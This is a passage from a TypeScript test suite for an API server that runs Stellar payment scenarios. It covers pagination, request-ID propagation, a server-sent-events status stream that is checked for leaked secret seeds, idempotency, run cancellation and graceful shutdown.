      expect(second.hasMore).toBe(false);

      const seen = [...first.items, ...second.items].map((run: { id: string }) => run.id);
      expect(seen).toEqual([...original].reverse());
      expect(seen).not.toContain(inserted.json().id);
    });

    it("keeps the bounded page-size limit and rejects malformed cursors", async () => {
      const app = createApp({ config: filterConfig });
      expect((await app.inject({ method: "GET", url: "/api/v1/runs?limit=101" })).statusCode).toBe(400);
      const malformed = await app.inject({ method: "GET", url: "/api/v1/runs?cursor=not-a-cursor" });
      expect(malformed.statusCode).toBe(400);
      expect(malformed.json().error.code).toBe("INVALID_REQUEST");
    });

    it("keeps the existing offset contract working alongside cursors", async () => {
      let now = Date.parse("2026-04-02T00:00:00.000Z");
      const app = createApp({ config: filterConfig, clock: () => (now += 1_000) });
      const ids: string[] = [];
      for (let index = 0; index < 3; index += 1) {
        const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
        ids.push(started.json().id as string);
        await waitForTerminal(app, started.json().id);
      }
      const page = (await app.inject({ method: "GET", url: "/api/v1/runs?limit=2&offset=1" })).json();
      expect(page.items.map((run: { id: string }) => run.id)).toEqual([ids[1], ids[0]]);
      expect(page.offset).toBe(1);
    });
  });

  // ── Issue #147: X-Request-ID propagation ─────────────────────────────────
  describe("request correlation ID propagation", () => {
    it("echoes an incoming X-Request-ID in the response header", async () => {
      const response = await createApp().inject({
        method: "GET",
        url: "/health",
        headers: { "x-request-id": "correlation-abc-123" },
      });
      expect(response.statusCode).toBe(200);
      expect(response.headers["x-request-id"]).toBe("correlation-abc-123");
    });

    it("generates and echoes an X-Request-ID when none is supplied", async () => {
      const response = await createApp().inject({ method: "GET", url: "/health" });
      expect(response.statusCode).toBe(200);
      expect(response.headers["x-request-id"]).toBeTruthy();
      expect(typeof response.headers["x-request-id"]).toBe("string");
    });

    it("propagates the correlation ID into run lifecycle logs and Horizon gateway calls", async () => {
      const events: RunLifecycleLog[] = [];
      const execute = vi.fn(async (_scenario: Scenario, options?: LedgerExecutionOptions): Promise<LedgerExecution> => {
        expect(options?.requestId).toBe("correlation-run-42");
        return { steps: [], assertions: [] };
      });
      const app = createApp({
        ledger: { execute },
        runLogger: { info: (event) => events.push(event) },
      });
      const response = await app.inject({
        method: "POST",
        url: "/api/v1/runs",
        headers: { "x-request-id": "correlation-run-42" },
        payload: { scenarioId: "xlm-payment", inputs: {} },
      });
      expect(response.statusCode).toBe(202);
      expect(response.headers["x-request-id"]).toBe("correlation-run-42");

      await vi.waitFor(() => expect(events).toHaveLength(2));
      expect(events.every((event) => event.requestId === "correlation-run-42")).toBe(true);
      expect(execute).toHaveBeenCalledOnce();
    });
  });

  // ── Issue #236: SSE run status stream ────────────────────────────────────
  describe("run status event stream", () => {
    function parseSse(body: string): Array<{ event: string; data: any }> {
      return body
        .split("\n\n")
        .filter((chunk) => chunk.trim().length > 0)
        .map((chunk) => {
          const event = /^event: (.+)$/m.exec(chunk)?.[1] ?? "message";
          const data = /^data: (.+)$/m.exec(chunk)?.[1] ?? "{}";
          return { event, data: JSON.parse(data) };
        });
    }

    it("streams sanitized status and step evidence and closes on terminal status", async () => {
      let resolveExecution!: (execution: LedgerExecution) => void;
      let executionOptions: LedgerExecutionOptions | undefined;
      const activeLedger: LedgerGateway = {
        execute: vi.fn((_scenario, options) => {
          executionOptions = options;
          return new Promise<LedgerExecution>((resolve) => { resolveExecution = resolve; });
        }),
      };
      const app = createApp({ ledger: activeLedger });
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const id = started.json().id as string;
      await vi.waitFor(() => expect(activeLedger.execute).toHaveBeenCalled());

      const streamPromise = app.inject({ method: "GET", url: `/api/v1/runs/${id}/events` });
      await vi.waitFor(() => expect(executionOptions).toBeDefined());
      executionOptions?.onStep?.({ id: "send-xlm", type: "payment", status: "passed", message: "Confirmed." });
      resolveExecution({
        steps: [{ id: "send-xlm", type: "payment", status: "passed", message: "Confirmed." }],
        assertions: [],
      });

      const response = await streamPromise;
      expect(response.statusCode).toBe(200);
      expect(response.headers["content-type"]).toContain("text/event-stream");
      const events = parseSse(response.body);
      expect(events.length).toBeGreaterThanOrEqual(2);
      expect(events[events.length - 1]!.event).toBe("run.completed");
      expect(events[events.length - 1]!.data).toMatchObject({ id, status: "passed" });
      expect(events.some((entry) => entry.event === "run.step")).toBe(true);
      expect(response.body).not.toMatch(/S[A-Z2-7]{55}/);
      expect(response.body).not.toContain("rawUpstream");
    });

    it("closes the stream when the configured timeout elapses", async () => {
      vi.useFakeTimers();
      try {
        const stalledLedger: LedgerGateway = { execute: vi.fn(() => new Promise<LedgerExecution>(() => undefined)) };
        const app = createApp({
          config: { ...config, runTimeoutMs: 60_000, sseTimeoutMs: 50 },
          ledger: stalledLedger,
        });
        const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
        const id = started.json().id as string;
        await vi.waitFor(() => expect(stalledLedger.execute).toHaveBeenCalled());

        const streamPromise = app.inject({ method: "GET", url: `/api/v1/runs/${id}/events` });
        await vi.advanceTimersByTimeAsync(60);
        const response = await streamPromise;
        expect(response.statusCode).toBe(200);
        expect(response.body).toContain("event: stream.timeout");
      } finally {
        vi.useRealTimers();
      }
    });

    it("closes the stream when the client disconnects", async () => {
      const stalledLedger: LedgerGateway = { execute: vi.fn(() => new Promise<LedgerExecution>(() => undefined)) };
      const app = createApp({ config: { ...config, runTimeoutMs: 60_000 }, ledger: stalledLedger });
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const id = started.json().id as string;
      await vi.waitFor(() => expect(stalledLedger.execute).toHaveBeenCalled());

      const controller = new AbortController();
      const streamPromise = app.inject({
        method: "GET",
        url: `/api/v1/runs/${id}/events`,
        signal: controller.signal,
      });
      controller.abort();
      await expect(streamPromise).rejects.toThrow();
    });

    it("documents the event stream in the OpenAPI document", async () => {
      const response = await createApp().inject({ method: "GET", url: "/openapi.json" });
      expect(response.statusCode).toBe(200);
      const doc = response.json();
      expect(doc.paths["/api/v1/runs/{runId}/events"]?.get).toBeDefined();
    });
  });

  // ── Issue #234: persistent idempotency records ───────────────────────────
  describe("idempotency with persistence", () => {
    it("deduplicates retries in memory when persistence is disabled", async () => {
      const app = createApp();
      const payload = { scenarioId: "xlm-payment", inputs: {} };
      const headers = { "idempotency-key": "idem-disabled-1" };
      const first = await app.inject({ method: "POST", url: "/api/v1/runs", headers, payload });
      expect(first.statusCode).toBe(202);
      const second = await app.inject({ method: "POST", url: "/api/v1/runs", headers, payload });
      expect(second.statusCode).toBe(202);
      expect(second.json().id).toBe(first.json().id);
    });

    it("rejects a conflicting request fingerprint with the existing conflict contract", async () => {
      const app = createApp();
      const headers = { "idempotency-key": "idem-conflict-1" };
      const first = await app.inject({
        method: "POST",
        url: "/api/v1/runs",
        headers,
        payload: { scenarioId: "xlm-payment", inputs: {} },
      });
      expect(first.statusCode).toBe(202);
      const conflict = await app.inject({
        method: "POST",
        url: "/api/v1/runs",
        headers,
        payload: { scenarioId: "xlm-payment", inputs: { amount: "999" } },
      });
      expect(conflict.statusCode).toBe(409);
      expect(conflict.json().error.code).toBe("IDEMPOTENCY_CONFLICT");
    });
  });

  // ── Issue #40: run cancellation endpoint ─────────────────────────────────
  describe("run cancellation", () => {
    it("transitions an active run to cancelled and returns 200 with the final report", async () => {
      let release!: (value: LedgerExecution) => void;
      const blockedLedger: LedgerGateway = {
        execute: vi.fn(() => new Promise<LedgerExecution>((resolve) => { release = resolve; })),
      };
      const app = createApp({ ledger: blockedLedger });
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      expect(started.statusCode).toBe(202);
      const id = started.json().id as string;
      await vi.waitFor(() => expect(blockedLedger.execute).toHaveBeenCalled());

      const cancelled = await app.inject({ method: "DELETE", url: `/api/v1/runs/${id}` });
      expect(cancelled.statusCode).toBe(200);
      expect(cancelled.json().status).toBe("cancelled");
      expect(cancelled.json().error).toMatchObject({ code: "RUN_CANCELLED", retryable: false });
      expect(cancelled.json().id).toBe(id);

      const report = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
      expect(report.json().status).toBe("cancelled");
      release({ steps: [], assertions: [] });
    });

    it("returns 409 RUN_ALREADY_TERMINAL when cancelling a terminal run", async () => {
      const app = createApp();
      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      const id = started.json().id as string;
      await vi.waitFor(async () => {
        const r = await app.inject({ method: "GET", url: `/api/v1/runs/${id}` });
        expect(r.json().status).toBe("passed");
      });
      const response = await app.inject({ method: "DELETE", url: `/api/v1/runs/${id}` });
      expect(response.statusCode).toBe(409);
      expect(response.json().error.code).toBe("RUN_ALREADY_TERMINAL");
    });

    it("returns 404 for a non-existent run ID", async () => {
      const app = createApp();
      const response = await app.inject({ method: "DELETE", url: "/api/v1/runs/00000000-0000-0000-0000-000000000000" });
      expect(response.statusCode).toBe(404);
      expect(response.json().error.code).toBe("RUN_NOT_FOUND");
    });

    it("exposes the DELETE /api/v1/runs/{runId} operation in the OpenAPI document", async () => {
      const response = await createApp().inject({ method: "GET", url: "/openapi.json" });
      expect(response.statusCode).toBe(200);
      const doc = response.json();
      expect(doc.paths["/api/v1/runs/{runId}"].delete).toBeDefined();
      expect(doc.paths["/api/v1/runs/{runId}"].delete.operationId).toBe("cancelRun");
    });
  });
});

describe("graceful shutdown", () => {
  it("keeps persistence open until an active run stores its final evidence", async () => {
    let resolveExecution!: (execution: LedgerExecution) => void;
    const execution = new Promise<LedgerExecution>((resolve) => { resolveExecution = resolve; });
    const activeLedger: LedgerGateway = { execute: vi.fn(() => execution) };
    const closeEvents: string[] = [];
    const runs = new RunService(new InMemoryRunStore(), activeLedger, {
      maxConcurrentRuns: 1,
      runTimeoutMs: 5_000,
      stepTimeoutMs: 1_000,
    });
    const persistenceClose = vi.fn(async () => {
      closeEvents.push("persistence.close");
    });
    const app = { runs, close: async () => { await persistenceClose(); } };
    const scenario = createScenarioRegistry().find("xlm-payment")!;
    const run = await runs.start(scenario);
    await vi.waitFor(() => expect(activeLedger.execute).toHaveBeenCalledTimes(1));

    const closing = closeAfterDrain(app, 1_000);

    expect(runs.draining).toBe(true);
    expect(persistenceClose).not.toHaveBeenCalled();
    await expect(runs.start(scenario)).rejects.toThrow("server is shutting down");
    resolveExecution({
      steps: [{ id: "send-xlm", type: "payment", status: "passed", message: "Confirmed." }],
      assertions: [{ type: "balanceEquals", status: "passed", expected: "5", actual: "5", message: "Balance matched." }],
    });

    await closing;

    expect(closeEvents).toEqual(["persistence.close"]);
  expect(await runs.get(run.id)).toMatchObject({ status: "passed", completedAt: expect.any(String) });
  });

  it("closes persistence when the bounded drain deadline expires and clears its timer", async () => {
    vi.useFakeTimers();
    try {
      const pendingDrain = new Promise<void>(() => {});
      const persistenceClose = vi.fn(async () => {});
      const app = {
        runs: { drain: () => pendingDrain },
        close: async () => { await persistenceClose(); },
      };
      const closing = closeAfterDrain(app, 100);

      await vi.advanceTimersByTimeAsync(100);
      await closing;

      expect(persistenceClose).toHaveBeenCalledOnce();
      expect(vi.getTimerCount()).toBe(0);
    } finally {
      vi.useRealTimers();
    }
  });
});
